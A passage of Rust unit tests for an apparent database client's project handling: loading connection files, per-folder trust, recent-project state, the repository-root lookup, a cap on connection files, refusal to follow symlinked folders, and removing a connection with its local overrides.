        write(dir.path(), "connections/b-ok.toml", "type = \"sqlite\"\npath = \"x.db\"\n");
        write(dir.path(), "connections/c-no-type.toml", "host = \"h\"\n");
        write(dir.path(), "connections/d-unknown.toml", "type = \"nosql9\"\n");
        let project = load(dir.path()).unwrap();
        let rows = project.connections(true, &env_of(&[]));
        let slugs: Vec<_> = rows.iter().map(|row| row.slug.as_str()).collect();
        assert_eq!(slugs, ["a-broken", "b-ok", "c-no-type", "d-unknown"]);
        assert!(rows[0].error.is_some() && rows[1].error.is_none() && rows[2].error.is_some() && rows[3].error.is_some());
        assert_eq!(rows[1].record.uri, format!("sqlite://{}", project.root.join("x.db").to_string_lossy().replacen(r"\\?\", "", 1)));
    }

    #[test]
    fn trust_is_per_folder_and_repository_and_the_state_round_trips_and_refuses_a_damaged_file() {
        let mut state = ProjectsState::default();
        let (folder, repo, other) = (Path::new("/work/app/db"), Path::new("/work/app"), Path::new("/elsewhere"));
        assert!(!state.is_trusted(folder, Some(repo)));
        state.trust(folder, Some(repo));
        state.trust(folder, Some(repo));
        assert_eq!(state.trusted.len(), 1);
        assert!(state.is_trusted(folder, Some(repo)));
        assert!(!state.is_trusted(folder, Some(other)), "the same folder in another repository is not trusted");
        assert!(!state.is_trusted(folder, None));
        assert!(!state.is_trusted(Path::new("/work/app/other"), Some(repo)));
        for n in 0..12 {
            state.opened(Path::new(&format!("/p/{n}")));
        }
        state.closed(Path::new("/p/3"));
        assert_eq!(state.recent.len(), RECENT_LIMIT);
        assert_eq!(state.recent[0], "/p/11");
        assert!(!state.open.contains(&"/p/3".to_owned()) && state.open.contains(&"/p/4".to_owned()));

        let dir = tempfile::tempdir().unwrap();
        let path = dir.path().join("projects.json");
        assert_eq!(ProjectsState::load(&path).unwrap(), ProjectsState::default());
        state.save(&path).unwrap();
        assert_eq!(ProjectsState::load(&path).unwrap(), state);
        std::fs::write(&path, "{ not json").unwrap();
        assert!(ProjectsState::load(&path).is_err(), "a file that cannot be read is not replaced by an empty list");
        std::fs::write(&path, r#"{"version":1,"open":["/a"],"newer":{"x":1}}"#).unwrap();
        let loaded = ProjectsState::load(&path).unwrap();
        assert_eq!(loaded.open, ["/a"]);
        assert!(loaded.extra.contains_key("newer"), "keys of a newer build are kept");
    }

    #[test]
    fn the_repository_root_is_the_nearest_dot_git() {
        let dir = tempfile::tempdir().unwrap();
        let nested = dir.path().join("a/b");
        std::fs::create_dir_all(&nested).unwrap();
        assert_eq!(repo_root(&nested).filter(|root| root.starts_with(dir.path())), None);
        std::fs::create_dir_all(dir.path().join("a/.git")).unwrap();
        assert_eq!(repo_root(&nested), Some(dir.path().join("a")));
    }

    #[test]
    fn a_connections_folder_with_too_many_files_is_cut_off_and_says_so() {
        let dir = project_dir();
        for n in 0..MAX_CONNECTIONS {
            write(dir.path(), &format!("connections/c{n:04}.toml"), "type = \"sqlite\"\npath = \"a.db\"\n");
        }
        let project = load(dir.path()).unwrap();
        assert!(!project.too_many && project.slots.len() == MAX_CONNECTIONS);
        write(dir.path(), "connections/zzz.toml", "type = \"sqlite\"\npath = \"a.db\"\n");
        let project = load(dir.path()).unwrap();
        assert!(project.too_many && project.slots.len() == MAX_CONNECTIONS);
        assert!(project.slot("zzz").is_none() && project.slot("c0000").is_some(), "the first by name are read");
    }

    #[cfg(unix)]
    #[test]
    fn a_symlinked_connections_or_local_folder_is_never_followed() {
        let outside = tempfile::tempdir().unwrap();
        write(outside.path(), "x.toml", "type = \"sqlite\"\npath = \"a.db\"\n");
        // connections/ is a link: the project does not open, and nothing is written or deleted through it.
        let dir = project_dir();
        std::fs::remove_dir_all(dir.path().join("connections")).unwrap();
        std::os::unix::fs::symlink(outside.path(), dir.path().join("connections")).unwrap();
        let reason = load(dir.path()).unwrap_err().to_string();
        assert!(reason.contains("symlink") && reason.contains("connections"), "{reason}");
        let file = ConnectionFile { kind: Some("sqlite".into()), path: Some("a.db".into()), ..Default::default() };
        assert!(add_connection(dir.path(), "new", &file).is_err());
        assert!(remove_connection(dir.path(), "x").is_err());
        assert!(outside.path().join("x.toml").exists() && !outside.path().join("new.toml").exists());
        // .tablex-local is a link: the same, for the save-password choice and the overrides.
        let dir = project_dir();
        write(dir.path(), "connections/x.toml", "type = \"sqlite\"\npath = \"a.db\"\n");
        std::os::unix::fs::symlink(outside.path(), dir.path().join(".tablex-local")).unwrap();
        assert!(load(dir.path()).unwrap_err().to_string().contains(".tablex-local"));
        assert!(set_save_password(dir.path(), "x", true).is_err());
        assert!(remove_connection(dir.path(), "x").is_err());
        assert!(dir.path().join("connections/x.toml").exists());
        assert!(!outside.path().join("connections").exists(), "nothing was made behind the link");
    }

    #[test]
    fn removing_a_connection_deletes_its_file_and_local_overrides() {
        let dir = project_dir();
        write(dir.path(), "connections/x.toml", "type = \"sqlite\"\npath = \"a.db\"\n");
        set_save_password(dir.path(), "x", true).unwrap();
        assert!(dir.path().join(".tablex-local/connections/x.toml").exists());
        assert!(load(dir.path()).unwrap().slot("x").unwrap().save_password);
        set_save_password(dir.path(), "x", false).unwrap();
        assert!(!dir.path().join(".tablex-local/connections/x.toml").exists());
        set_save_password(dir.path(), "x", true).unwrap();
        remove_connection(dir.path(), "x").unwrap();
        assert!(!dir.path().join("connections/x.toml").exists() && !dir.path().join(".tablex-local/connections/x.toml").exists());
    }
}
